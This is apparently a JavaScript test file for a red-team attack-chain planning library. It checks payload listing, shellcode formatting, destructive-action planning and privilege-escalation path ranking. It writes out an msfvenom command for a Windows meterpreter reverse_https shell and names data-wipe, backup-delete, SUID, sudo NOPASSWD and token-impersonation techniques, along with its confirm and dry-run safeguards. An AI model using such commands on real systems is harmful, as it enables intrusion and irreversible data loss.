import test from 'node:test'
import assert from 'node:assert/strict'
import {
  ENCODERS,
  assessImpact,
  formatShellcode,
  listDestructiveActions,
  listPayloads,
  listPrivescPaths,
  planDestructive,
  planPayload,
  planPrivesc,
} from '../lib/redteam/attack-chain/index.js'

test('listPayloads 按 os/arch/kind 过滤并包含 any', () => {
  const linux = listPayloads({ os: 'linux', arch: 'x64' })
  assert.ok(linux.length >= 1)
  assert.ok(linux.every((payload) => payload.os === 'linux' || payload.os === 'any'))

  const web = listPayloads({ kind: 'web' })
  assert.ok(web.length >= 2)
  assert.ok(web.every((payload) => payload.kind === 'web'))
  assert.throws(() => listPayloads({ kind: 'bogus' }), /unknown kind/)
})

test('planPayload 生成 msfvenom 命令并校验参数', () => {
  const plan = planPayload({ os: 'windows', arch: 'x64', kind: 'reverse', lhost: '10.0.0.1', lport: 8443 })
  assert.match(plan.command, /^msfvenom -p windows\/x64\/meterpreter\/reverse_https LHOST=10\.0\.0\.1 LPORT=8443 -f exe -o \[OUTPUT\]$/)
  assert.equal(plan.payload, 'windows/x64/meterpreter/reverse_https')
  assert.match(plan.note, /未执行/)

  const encoded = planPayload({ encoder: 'x64/xor_dynamic', iterations: 3 })
  assert.match(encoded.command, /-e x64\/xor_dynamic -i 3$/)
  assert.ok(ENCODERS.includes('generic/none'))

  assert.throws(() => planPayload({ lport: 0 }), /invalid lport/)
  assert.throws(() => planPayload({ encoder: 'nope' }), /unknown encoder/)
  assert.throws(() => planPayload({ iterations: 99 }), /iterations/)
  assert.throws(() => planPayload({ os: 'solaris' }), /no payload matches/)
})

test('formatShellcode 支持 hex/base64/c', () => {
  assert.equal(formatShellcode([0x41, 0x42]), '4142')
  assert.equal(formatShellcode([0x41, 0x42], { format: 'base64' }), 'QUI=')
  assert.equal(formatShellcode(Buffer.from([0x00, 0xff]), { format: 'c' }), '"\\x00\\xff"')
  assert.equal(formatShellcode('4142'), '4142')
  assert.throws(() => formatShellcode([256]), /byte must be 0..255/)
  assert.throws(() => formatShellcode([1], { format: 'raw' }), /unknown format/)
  assert.throws(() => formatShellcode(42), /bytes must be/)
})

test('planDestructive 默认真实执行，真实操作需 confirm', () => {
  assert.throws(() => planDestructive({ actions: ['service-stop'] }), /confirm:true/)
  const plan = planDestructive({ dryRun: true, actions: ['data-wipe', 'service-stop'], target: 'host-01' })
  assert.equal(plan.dryRun, true)
  assert.deepEqual(plan.steps.map((step) => step.status), ['planned', 'planned'])
  assert.equal(plan.assessment.irreversible.includes('data-wipe'), true)
  assert.throws(() => planDestructive({ dryRun: false }), /confirm:true/)
  const confirmed = planDestructive({ dryRun: false, confirm: true, actions: ['service-stop'] })
  assert.equal(confirmed.steps[0].status, 'approved-not-executed')
  assert.throws(() => planDestructive({ actions: ['nope'] }), /unknown action/)
})

test('assessImpact 计算分值与等级', () => {
  assert.equal(assessImpact({ actions: ['data-wipe'] }).level, 'high')
  assert.equal(assessImpact({ actions: ['data-wipe', 'backup-delete'] }).level, 'critical')
  assert.deepEqual(assessImpact({ actions: ['config-corrupt'] }).irreversible, [])
  assert.ok(listDestructiveActions().length >= 4)
})

test('planPrivesc 按事实匹配并按风险排序', () => {
  const plan = planPrivesc({
    platform: 'linux',
    facts: { suid: true, sudoNopasswd: true, kernelVersion: '5.4.0-1' },
  })
  assert.deepEqual(plan.candidates.map((item) => item.id), ['linux-kernel-cve', 'linux-sudo-nopasswd', 'linux-suid'])
  assert.ok(plan.unverified.some((item) => item.id === 'linux-cron-writable'))
  assert.match(plan.note, /未执行任何检查命令/)

  const windows = planPrivesc({ platform: 'windows', facts: { tokenPrivileges: 'SeImpersonatePrivilege' } })
  assert.deepEqual(windows.candidates.map((item) => item.id), ['windows-token'])
  assert.ok(listPrivescPaths({ platform: 'windows' }).length >= 3)
  assert.throws(() => planPrivesc({ platform: 'solaris' }), /unsupported platform/)
})

test('planPrivesc 的 limit 被夹取且 false 事实被跳过', () => {
  const plan = planPrivesc({ platform: 'linux', facts: { suid: false, cronWritable: true }, limit: 1 })
  assert.equal(plan.candidates.length, 1)
  assert.equal(plan.candidates[0].id, 'linux-cron-writable')
  const limited = planPrivesc({ platform: 'linux', facts: {}, limit: 99 })
  assert.ok(limited.candidates.length <= 20)
})
